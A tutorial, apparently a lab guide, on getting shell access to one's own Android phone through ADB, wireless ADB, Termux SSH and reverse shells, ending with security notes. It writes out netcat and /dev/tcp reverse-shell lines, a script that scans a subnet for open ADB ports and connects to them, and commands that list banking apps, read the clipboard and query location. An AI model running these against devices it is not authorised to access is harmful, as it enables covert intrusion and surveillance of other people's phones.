# Remote Shell on Your Own Phone

## Overview

Get a command-line shell on your phone from your laptop. Covers USB debugging (ADB), wireless ADB, reverse shells, and SSH server on Android.

---

## 1. ADB — Android Debug Bridge (USB)

### Enable Developer Options

1. **Settings → About phone → Tap "Build number" 7 times**
2. **Settings → Developer options → Enable USB debugging**

### Connect via USB

```bash
sudo apt install -y adb
adb devices
# Authorize on phone when prompted
adb shell
```

You now have a shell on your phone. Try:

```bash
ls /sdcard
id
ps -A
netstat -tlnp
dumpsys battery
```

### Pull/push files

```bash
adb pull /sdcard/DCIM/Camera/photo.jpg .
adb push myfile.txt /sdcard/
```

### Install apps silently

```bash
adb install app.apk
```

### Screen recording

```bash
adb shell screenrecord /sdcard/demo.mp4
adb pull /sdcard/demo.mp4
```

### Screenshot

```bash
adb shell screencap /sdcard/screen.png
adb pull /sdcard/screen.png
```

---

## 2. ADB Over Wi-Fi (No USB)

### Step 1 — Connect via USB first

```bash
adb devices
adb tcpip 5555
```

### Step 2 — Disconnect USB, find phone IP

```bash
# On phone: Settings → About phone → Status → IP address
# Or from ADB shell:
adb shell ip addr show wlan0
```

### Step 3 — Connect wirelessly

```bash
adb connect 192.168.1.10:5555
adb shell
```

Now you have a remote shell over Wi-Fi. Disconnect USB, walk around your house.

### Revert to USB mode

```bash
adb disconnect 192.168.1.10:5555
adb usb
```

---

## 3. Reverse Shell (Phone connects back to you)

This works when you can make the phone initiate a connection to your laptop (useful if phone is on a different network or behind NAT).

### On your laptop — listen for connection

```bash
nc -lvnp 4444
```

### On phone (via ADB shell) — connect back

```bash
adb shell

# If netcat is available on phone
nc 192.168.1.5 4444 -e /system/bin/sh

# Or with bash
bash -i >& /dev/tcp/192.168.1.5/4444 0>&1
```

If the phone doesn't have netcat, use Termux (install from F-Droid).

### Termux reverse shell

```bash
# On phone using Termux
pkg install openssl
# Connect back to laptop
sh -i >& /dev/tcp/YOUR_LAPTOP_IP/4444 0>&1
```

---

## 4. SSH Server on Android (Full Remote Access)

### Install Termux + OpenSSH

1. Install **Termux** from F-Droid (not Play Store — it's outdated)
2. Open Termux:

```bash
pkg update && pkg upgrade
pkg install openssh

# Set a password
passwd

# Start SSH server
sshd

# Check IP
ip addr show wlan0
```

### Connect from laptop

```bash
ssh -p 8022 u0_aXXX@192.168.1.10
# Default user is displayed in Termux prompt

# Or use ADB to get the username
adb shell "echo $USER"
```

### SSH over internet (with port forwarding)

```bash
# On phone (Termux)
ssh -R 2222:localhost:8022 user@vps-ip

# On your laptop
ssh -J user@vps-ip -p 2222 u0_aXXX@localhost
```

Now you can shell into your phone from anywhere in the world.

---

## 5. Full Lab — ADB + Reverse Shell Automation

```bash
#!/bin/bash
# Get a remote shell on your phone

echo "=== Phone Shell Lab ==="

# Check ADB
if ! command -v adb &>/dev/null; then
    sudo apt install -y adb
fi

# Try USB first
echo "[*] Checking for USB devices..."
adb devices | grep -w device
if [ $? -eq 0 ]; then
    echo "[+] USB device found. Opening shell..."
    adb shell
    exit 0
fi

# Try wireless ADB
echo "[*] No USB device found. Trying wireless..."
for ip in 192.168.1.{1..254}; do
    result=$(adb connect $ip:5555 2>&1)
    if echo "$result" | grep -q "connected"; then
        echo "[+] Connected to $ip:5555"
        adb shell
        exit 0
    fi
done

echo "[-] No phone found. Connect via USB and enable debugging."
```

---

## 6. What You Can Do From the Shell

```bash
# File system exploration
find /sdcard -name "*.db"
cat /proc/version

# Network info
ip addr
netstat -tlnp
dumpsys connectivity

# Running apps
dumpsys activity activities | grep -E "ACTIVITY|packageName"

# Installed packages
pm list packages | grep -i bank
pm list packages | grep -i social

# Battery health
dumpsys battery | grep -E "level|temperature|voltage"

# Sensors
dumpsys sensorservice

# Camera
dumpsys media.camera

# GPS
dumpsys location

# Clipboard
content read --uri content://clipboard

# Storage
df -h
du -sh /sdcard/*
```

---

## 7. iOS (Limited — No Real Shell Without Jailbreak)

iOS doesn't expose a shell without jailbreaking.

### If you have a jailbroken iPhone:

```bash
# Install OpenSSH from Cydia
# Connect via SSH
ssh root@192.168.1.10
# Default password: alpine
```

### Without jailbreak — use Xcode debugging

```bash
# iOS Developer Mode (Xcode required on Mac)
# Limited to app debugging, not a full shell
```

---

## Tools Summary

| Method | Requires | Level of access |
|---|---|---|
| ADB USB | USB cable | Full Android shell |
| ADB Wi-Fi | One-time USB + same network | Full Android shell |
| Reverse shell | Phone-initiated connection | Shell via netcat |
| Termux SSH | Termux app + same network | Full Linux userspace |
| SSH over internet | VPS + Termux | Full Linux userspace |
| iOS + jailbreak | Jailbroken iPhone | Full shell (root) |

---

## Security Notes

- **Remove the ADB authentication** from your phone after the lab (Developer options → Revoke USB debugging authorizations)
- **ADB leaves debugging enabled** — don't keep it on permanently
- **SSH on Termux** runs as a non-root user (limited but still dangerous if exposed)
- **Wireless ADB on port 5555** is visible to anyone on your network
- Never leave remote shell access enabled on a phone you carry daily
- After the lab: `adb kill-server`, disable Developer options, uninstall Termux
